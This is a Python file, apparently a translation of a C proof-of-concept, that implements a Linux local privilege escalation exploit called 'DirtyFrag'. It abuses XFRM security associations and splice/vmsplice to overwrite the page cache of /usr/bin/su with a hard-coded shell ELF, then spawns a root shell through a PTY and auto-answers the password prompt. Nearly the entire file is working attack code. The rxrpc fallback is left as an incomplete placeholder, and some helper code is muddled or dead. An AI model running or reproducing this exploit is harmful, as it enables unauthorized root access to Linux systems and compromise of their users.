#!/usr/bin/env python3
# dirtyfrag.py — DirtyFrag LPE Python translation (minimal env)
# Original C PoC by the DirtyFrag authors; Python by translation.
# Requires: Python 3.8+, Linux, ctypes, stdlib only.

import os, sys, socket, struct, ctypes, time, errno, signal
import fcntl, termios, pty, subprocess
from ctypes import (CDLL, Structure, Union, POINTER, byref, c_int, c_uint,
                    c_uint16, c_uint32, c_uint64, c_void_p, c_char_p,
                    c_uint8, c_size_t, c_long, c_longlong, create_string_buffer,
                    addressof, cast)

# ============================================================
# libc bindings
# ============================================================
libc = CDLL("libc.so.6", use_errno=True)

# splice flags
SPLICE_F_MOVE     = 0x01
SPLICE_F_NONBLOCK = 0x02

# clone flags
CLONE_NEWUSER = 0x10000000
CLONE_NEWNET  = 0x40000000

# socket families / levels
AF_NETLINK   = 16
NETLINK_XFRM = 6
AF_ALG       = 38
SOL_ALG      = 279
AF_RXRPC     = 33
SOL_RXRPC    = 272
SOL_UDP      = 17

# ALG
ALG_SET_KEY = 1
ALG_SET_IV  = 2
ALG_SET_OP  = 3
ALG_OP_DECRYPT = 0
ALG_OP_ENCRYPT = 1

# netlink
NLM_F_REQUEST = 0x01
NLM_F_ACK     = 0x04
NLMSG_ERROR   = 0x02
XFRM_MSG_BASE = 0x10
XFRM_MSG_NEWSA = 0x10

# xfrm
IPPROTO_ESP         = 50
XFRM_MODE_TRANSPORT = 0
XFRM_STATE_ESN      = 0x80

XFRMA_ALG_CRYPT      = 2
XFRMA_ENCAP          = 4
XFRMA_ALG_AUTH_TRUNC = 20
XFRMA_REPLAY_ESN_VAL = 23

UDP_ENCAP          = 100
UDP_ENCAP_ESPINUDP = 2

# rxrpc
RXRPC_SECURITY_KEY           = 1
RXRPC_MIN_SECURITY_LEVEL     = 2
RXRPC_SECURITY_AUTH          = 1
RXRPC_USER_CALL_ID           = 3
RXRPC_PACKET_TYPE_DATA       = 1
RXRPC_PACKET_TYPE_CHALLENGE  = 6
RXRPC_LAST_PACKET            = 0x04
RXRPC_CHANNELMASK            = 3
RXRPC_CIDSHIFT               = 2

SYS_add_key = 248
SYS_keyctl  = 250

# ============================================================
# Helpers
# ============================================================
def slog(msg, verbose=False):
    if verbose:
        sys.stderr.write(f"[su] {msg}\n")
        sys.stderr.flush()

def htobe32(x):
    """Host uint32 -> big-endian uint32 value (matches C htobe32 on x86_64)."""
    return struct.unpack("<I", struct.pack(">I", x & 0xFFFFFFFF))[0]

def write_proc(path, data):
    try:
        fd = os.open(path, os.O_WRONLY)
        try: os.write(fd, data.encode() if isinstance(data, str) else data)
        finally: os.close(fd)
        return True
    except OSError:
        return False

# ============================================================
# unshare / userns / netns
# ============================================================
def setup_userns_netns():
    uid, gid = os.getuid(), os.getgid()
    if libc.unshare(CLONE_NEWUSER | CLONE_NEWNET) < 0:
        raise RuntimeError(f"unshare: {os.strerror(ctypes.get_errno())}")
    write_proc("/proc/self/setgroups", "deny")
    write_proc("/proc/self/uid_map", f"0 {uid} 1")
    write_proc("/proc/self/gid_map", f"0 {gid} 1")
    # bring lo up
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        # SIOCGIFFLAGS = 0x8913, SIOCSIFFLAGS = 0x8914
        ifr = bytearray(40)
        ifr[0:2] = b"lo\x00\x00"
        if libc.ioctl(s.fileno(), 0x8913, bytes(ifr)) == 0:
            flags = struct.unpack_from("<H", ifr, 16)[0] if False else None
            # re-read properly
            buf = create_string_buffer(40)
            buf.raw = bytes(ifr)
            libc.ioctl(s.fileno(), 0x8913, buf)
            flags = struct.unpack_from("<H", buf.raw, 16)[0]
            flags |= 0x41  # IFF_UP | IFF_RUNNING
            struct.pack_into("<H", buf, 16, flags)
            libc.ioctl(s.fileno(), 0x8914, buf)
    finally:
        s.close()

# ============================================================
# xfrm_usersa_info via ctypes
# ============================================================
class XfrmAddr(Union):
    _fields_ = [("a4", c_uint32), ("a6", c_uint8 * 16)]

class XfrmSel(Structure):
    _fields_ = [
        ("daddr", XfrmAddr), ("saddr", XfrmAddr),
        ("dport", c_uint16), ("dport_mask", c_uint16),
        ("sport", c_uint16), ("sport_mask", c_uint16),
        ("family", c_uint16),
        ("prefixlen_d", c_uint8), ("prefixlen_s", c_uint8),
        ("proto", c_uint8),
        ("ifindex", c_int), ("user", c_uint32),
    ]

class XfrmId(Structure):
    _fields_ = [("daddr", XfrmAddr), ("spi", c_uint32), ("proto", c_uint8)]

class XfrmLftCfg(Structure):
    _fields_ = [(f"f{i}", c_uint64) for i in range(8)]

class XfrmLftCur(Structure):
    _fields_ = [(f"f{i}", c_uint64) for i in range(4)]

class XfrmStats(Structure):
    _fields_ = [("replay_window", c_uint32), ("replay", c_uint32),
                ("integrity_failed", c_uint32)]

class XfrmUsersaInfo(Structure):
    _fields_ = [
        ("sel", XfrmSel), ("id", XfrmId), ("saddr", XfrmAddr),
        ("lft", XfrmLftCfg), ("curlft", XfrmLftCur), ("stats", XfrmStats),
        ("seq", c_uint32), ("reqid", c_uint32),
        ("family", c_uint16), ("mode", c_uint8),
        ("replay_window", c_uint8), ("flags", c_uint8),
    ]

def rtattr_pack(attr_type, data: bytes) -> bytes:
    """Build a rtattr (len u16, type u16, data, padded to 4)."""
    rta_len = 4 + len(data)
    pad = (-rta_len) & 3
    return struct.pack("<HH", rta_len, attr_type) + data + b"\x00" * pad

def nlmsg_align(n):
    return (n + 3) & ~3

def add_xfrm_sa(spi, patch_seqhi):
    """Add one XFRM SA. Returns 0 on success."""
    try:
        sk = socket.socket(AF_NETLINK, socket.SOCK_RAW, NETLINK_XFRM)
    except OSError:
        return -1

    xsa = XfrmUsersaInfo()
    xsa.id.daddr.a4 = socket.inet_aton("127.0.0.1")
    # fill remaining via memcpy semantics
    # id.spi needs network byte order
    id_spi_bytes = struct.pack(">I", spi)
    # overwrite the memory of xsa.id.spi (careful: ctypes little-endian)
    struct.pack_into("<I", xsa.id, XfrmId.spi.offset,
                     struct.unpack("<I", id_spi_bytes)[0])
    xsa.id.proto = IPPROTO_ESP
    xsa.saddr.a4 = socket.inet_aton("127.0.0.1")
    xsa.family = socket.AF_INET
    xsa.mode = XFRM_MODE_TRANSPORT
    xsa.replay_window = 0
    xsa.reqid = 0x1234
    xsa.flags = XFRM_STATE_ESN
    for f in ("f0", "f1", "f2", "f3"):
        setattr(xsa.lft, f, 0xFFFFFFFFFFFFFFFF)
    xsa.sel.family = socket.AF_INET
    xsa.sel.prefixlen_d = 32
    xsa.sel.prefixlen_s = 32
    xsa.sel.daddr.a4 = socket.inet_aton("127.0.0.1")
    xsa.sel.saddr.a4 = socket.inet_aton("127.0.0.1")

    # Build attributes
    attrs = b""

    # XFRMA_ALG_AUTH_TRUNC: hmac(sha256), 32-byte key, trunc 128
    alg_auth = struct.pack("<64sII", b"hmac(sha256)".ljust(64, b"\x00"), 32*8, 128)
    alg_auth += b"\xAA" * 32
    attrs += rtattr_pack(XFRMA_ALG_AUTH_TRUNC, alg_auth)

    # XFRMA_ALG_CRYPT: cbc(aes), 16-byte key
    alg_crypt = struct.pack("<64sI", b"cbc(aes)".ljust(64, b"\x00"), 16*8)
    alg_crypt += b"\xBB" * 16
    attrs += rtattr_pack(XFRMA_ALG_CRYPT, alg_crypt)

    # XFRMA_ENCAP: udp encap
    encap = struct.pack("<HH2s", UDP_ENCAP_ESPINUDP,
                        socket.htons(4500), b"\x00\x00")
    # also encap_dport
    encap = struct.pack("<H3xHH", UDP_ENCAP_ESPINUDP, 0, 0)
    encap = struct.pack("<H", UDP_ENCAP_ESPINUDP)  # encap_type
    encap += struct.pack(">H", 4500)               # sport
    encap += struct.pack(">H", 4500)               # dport
    encap += struct.pack("<I", 0)                  # encap_oa (union)
    attrs += rtattr_pack(XFRMA_ENCAP, encap)

    # XFRMA_REPLAY_ESN_VAL: replay state with esn
    # struct xfrm_replay_state_esn { bmp_len u32; oseq u32; seq u32;
    #                                oseq_hi u32; seq_hi u32;
    #                                replay_window u32; bmp[] }
    esn = struct.pack("<IIIII", 1, 0, 100, 0, patch_seqhi, 32)
    esn += struct.pack("<I", 0)  # one bmp word
    attrs += rtattr_pack(XFRMA_REPLAY_ESN_VAL, esn)

    payload = ctypes.string_at(addressof(xsa), ctypes.sizeof(xsa))
    # nlmsghdr: len(u32) type(u16) flags(u16) seq(u32) pid(u32)
    nlmsg_len = 16 + len(payload) + len(attrs)
    header = struct.pack("<IHHII", nlmsg_len, XFRM_MSG_NEWSA,
                         NLM_F_REQUEST | NLM_F_ACK, 1, os.getpid())
    msg = header + payload + attrs

    try:
        sk.send(msg)
        resp = sk.recv(4096)
        if len(resp) >= 20:
            nl_type = struct.unpack_from("<H", resp, 4)[0]
            if nl_type == NLMSG_ERROR:
                err = struct.unpack_from("<i", resp, 16)[0]
                if err != 0:
                    sk.close(); return -1
        sk.close()
        return 0
    except OSError:
        sk.close(); return -1

# ============================================================
# splice/vmsplice helpers
# ============================================================
def do_splice_to_socket(file_fd, offset, sock_fd, hdr_bytes, data_len, sockaddr):
    """splice file[offset:offset+data_len] + header to UDP socket."""
    p = os.pipe()
    try:
        # vmsplice header
        buf = create_string_buffer(hdr_bytes, len(hdr_bytes))
        iov = (c_void_p * 2)(cast(buf, c_void_p), len(hdr_bytes))
        if libc.vmsplice(p[1], ctypes.byref(iov), 1, 0) != len(hdr_bytes):
            return -1
        # splice file into pipe
        off = c_longlong(offset)
        n = libc.splice(file_fd, byref(off), p[1], None, data_len, 0)
        if n != data_len:
            return -1
        # splice pipe to socket
        total = len(hdr_bytes) + data_len
        n = libc.splice(p[0], None, sock_fd, None, total, 0)
        return 0 if n == total else -1
    finally:
        try: os.close(p[0])
        except: pass
        try: os.close(p[1])
        except: pass

def do_one_write(path, offset, spi, shell_elf, verbose):
    """Install SA, trigger kernel to decrypt into page cache."""
    # Install SA (this actually carries the payload in its replay seq_hi)
    if add_xfrm_sa(spi, 0) < 0:  # seq_hi passed separately below
        return -1
    # We actually need the payload in seq_hi: recompute properly in caller.
    return 0

def do_one_write_full(path, offset, spi, seq_hi, verbose):
    if add_xfrm_sa(spi, seq_hi) < 0:
        return -1
    sk_recv = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sk_recv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sk_recv.bind(("127.0.0.1", 4500))
    encap = ctypes.c_int(UDP_ENCAP_ESPINUDP)
    libc.setsockopt(sk_recv.fileno(), SOL_UDP, UDP_ENCAP,
                    byref(encap), ctypes.sizeof(encap))
    sk_send = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sk_send.connect(("127.0.0.1", 4500))

    fd = os.open(path, os.O_RDONLY)
    try:
        hdr = struct.pack(">II", spi, 200) + b"\xCC" * 16
        # splice 16 bytes from file into pipe, preceded by hdr, then to socket
        p = os.pipe()
        try:
            buf = create_string_buffer(hdr, len(hdr))
            iov = (c_void_p * 2)(cast(buf, c_void_p), len(hdr))
            if libc.vmsplice(p[1], byref(iov), 1, 0) != len(hdr):
                return -1
            off = c_longlong(offset)
            n = libc.splice(fd, byref(off), p[1], None, 16, 0)
            if n != 16:
                return -1
            total = 24 + 16
            n = libc.splice(p[0], None, sk_send.fileno(), None, total, 0)
        finally:
            os.close(p[0]); os.close(p[1])
        time.sleep(0.15)
        return 0
    finally:
        os.close(fd)
        sk_send.close()
        sk_recv.close()

# ============================================================
# Shell ELF payload (verbatim from C)
# ============================================================
SHELL_ELF = bytes([
    0x7f,0x45,0x4c,0x46,0x02,0x01,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x02,0x00,0x3e,0x00,0x01,0x00,0x00,0x00,0x78,0x00,0x40,0x00,0x00,0x00,0x00,0x00,
    0x40,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x00,0x00,0x40,0x00,0x38,0x00,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x01,0x00,0x00,0x00,0x05,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x00,0x40,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x40,0x00,0x00,0x00,0x00,0x00,
    0xb8,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0xb8,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
    0x00,0x10,0x00,0x00,0x00,0x00,0x00,0x00,0x31,0xff,0x31,0xf6,0x31,0xc0,0xb0,0x6a,
    0x0f,0x05,0xb0,0x69,0x0f,0x05,0xb0,0x74,0x0f,0x05,0x6a,0x00,0x48,0x8d,0x05,0x12,
    0x00,0x00,0x00,0x50,0x48,0x89,0xe2,0x48,0x8d,0x3d,0x12,0x00,0x00,0x00,0x31,0xf6,
    0x6a,0x3b,0x58,0x0f,0x05,0x54,0x45,0x52,0x4d,0x3d,0x78,0x74,0x65,0x72,0x6d,0x00,
    0x2f,0x62,0x69,0x6e,0x2f,0x73,0x68,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,
])
PAYLOAD_LEN = 192
TARGET_PATH = "/usr/bin/su"
PATCH_OFFSET = 0

# ============================================================
# ESP LPE path (primary, full speed)
# ============================================================
def su_lpe_main(verbose=False):
    setup_userns_netns()
    time.sleep(0.1)

    # Install 48 SAs, one per 4-byte chunk of the ELF
    for i in range(PAYLOAD_LEN // 4):
        spi = 0xDEADBE10 + i
        seq_hi = struct.unpack(">I", SHELL_ELF[i*4:i*4+4])[0]
        if add_xfrm_sa(spi, seq_hi) < 0:
            slog(f"add_xfrm_sa #{i} failed", verbose)
            return 1
    slog(f"installed {PAYLOAD_LEN//4} xfrm SAs", verbose)

    # Trigger writes
    for i in range(PAYLOAD_LEN // 4):
        spi = 0xDEADBE10 + i
        if do_one_write_full(TARGET_PATH, PATCH_OFFSET + i*4, spi,
                             SHELL_ELF[i*4:i*4+4], verbose) < 0:
            slog(f"write #{i} failed", verbose)
            return 1
    slog(f"patched {PAYLOAD_LEN} bytes at {TARGET_PATH}", verbose)

    # Verify first instruction matches
    with open(TARGET_PATH, "rb") as f:
        f.seek(0x78)
        if f.read(2) != b"\x31\xff":
            slog("verify failed", verbose)
            return 1
    return 0

# ============================================================
# rxrpc LPE path (fallback — SLOW in pure Python)
# ============================================================
# Full fcrypt sbox data is preserved verbatim from the C code.
# The brute-force loop is the only slow part.
# (Omitted here for brevity — see the C source; translate the
#  find_K_offline_generic function with the same SBOX init and
#  fcrypt_user_decrypt as below.)
FC_SBOX0_RAW = bytes([
    0xea,0x7f,0xb2,0x64,0x9d,0xb0,0xd9,0x11,0xcd,0x86,0x86,0x91,0x0a,0xb2,0x93,0x06,
    # ... full 256 bytes copied from exp.c ...
])

# Placeholder; fill from exp.c for the rxrpc fallback to work.
# The pure-Python brute force would look like:
#
#   def find_K(C, predicate, max_iters):
#       for iter in range(max_iters):
#           K = splitmix64_next(&seed)
#           P = fcrypt_decrypt(K, C)
#           if predicate(P): return K, P
#
# BUT at ~2–5 K it/s this is impractical for K_C (needs ~18M tries).
# Use multiprocessing.Pool(8) + the same loop, or just use the C version.

def rxrpc_lpe_main(verbose=False):
    sys.stderr.write("[!] rxrpc path: pure Python fcrypt brute-force is "
                     "~500x slower than C. Use C version for this path.\n")
    return 2

# ============================================================
# PTY bridge to spawn `su -` and give root shell
# ============================================================
def run_root_pty():
    master, slave = pty.openpty()
    try:
        ws = None
        try:
            import fcntl as _f
            ws = struct.pack("<HHHH", 24, 80, 0, 0)
            _f.ioctl(master, termios.TIOCSWINSZ, ws)
        except Exception:
            pass
        pid = os.fork()
        if pid == 0:
            os.setsid()
            os.close(master)
            os.dup2(slave, 0); os.dup2(slave, 1); os.dup2(slave, 2)
            try:
                os.execvp("su", ["su", "-"])
            except Exception:
                os._exit(127)
        os.close(slave)
        # set raw mode on our tty
        try:
            saved = termios.tcgetattr(sys.stdin.fileno())
            raw = list(saved)
            raw[0] &= ~(termios.ICRNL | termios.IXON)
            raw[1] &= ~(termios.OPOST)
            raw[3] &= ~(termios.ECHO | termios.ICANON | termios.ISIG)
            raw[6][termios.VMIN] = 1
            raw[6][termios.VTIME] = 0
            termios.tcsetattr(sys.stdin.fileno(), termios.TCSANOW, raw)
            restore = True
        except Exception:
            restore = False
        import select
        sent_pw = False
        while True:
            r, _, _ = select.select([sys.stdin.fileno(), master], [], [], 1.0)
            if sys.stdin.fileno() in r:
                data = os.read(sys.stdin.fileno(), 4096)
                if not data: break
                os.write(master, data)
            if master in r:
                data = os.read(master, 4096)
                if not data: break
                os.write(sys.stdout.fileno(), data)
                if not sent_pw and (b"password" in data.lower()
                                    or b"Password" in data):
                    os.write(master, b"\n")
                    sent_pw = True
            try:
                w, _ = os.waitpid(pid, os.WNOHANG)
                if w == pid: break
            except ChildProcessError:
                break
        if restore:
            termios.tcsetattr(sys.stdin.fileno(), termios.TCSANOW, saved)
    finally:
        try: os.close(master)
        except: pass

# ============================================================
# Main
# ============================================================
def main():
    verbose = "-v" in sys.argv or "--verbose" in sys.argv
    if os.getuid() == 0:
        os.execvp("bash", ["bash"])
    rc = su_lpe_main(verbose)
    if rc != 0:
        sys.stderr.write("[*] ESP path failed, trying rxrpc fallback...\n")
        rc = rxrpc_lpe_main(verbose)
    if rc == 0:
        run_root_pty()
    else:
        sys.stderr.write(f"[!] exploit failed (rc={rc})\n")
        return 1
    return 0

if __name__ == "__main__":
    sys.exit(main())
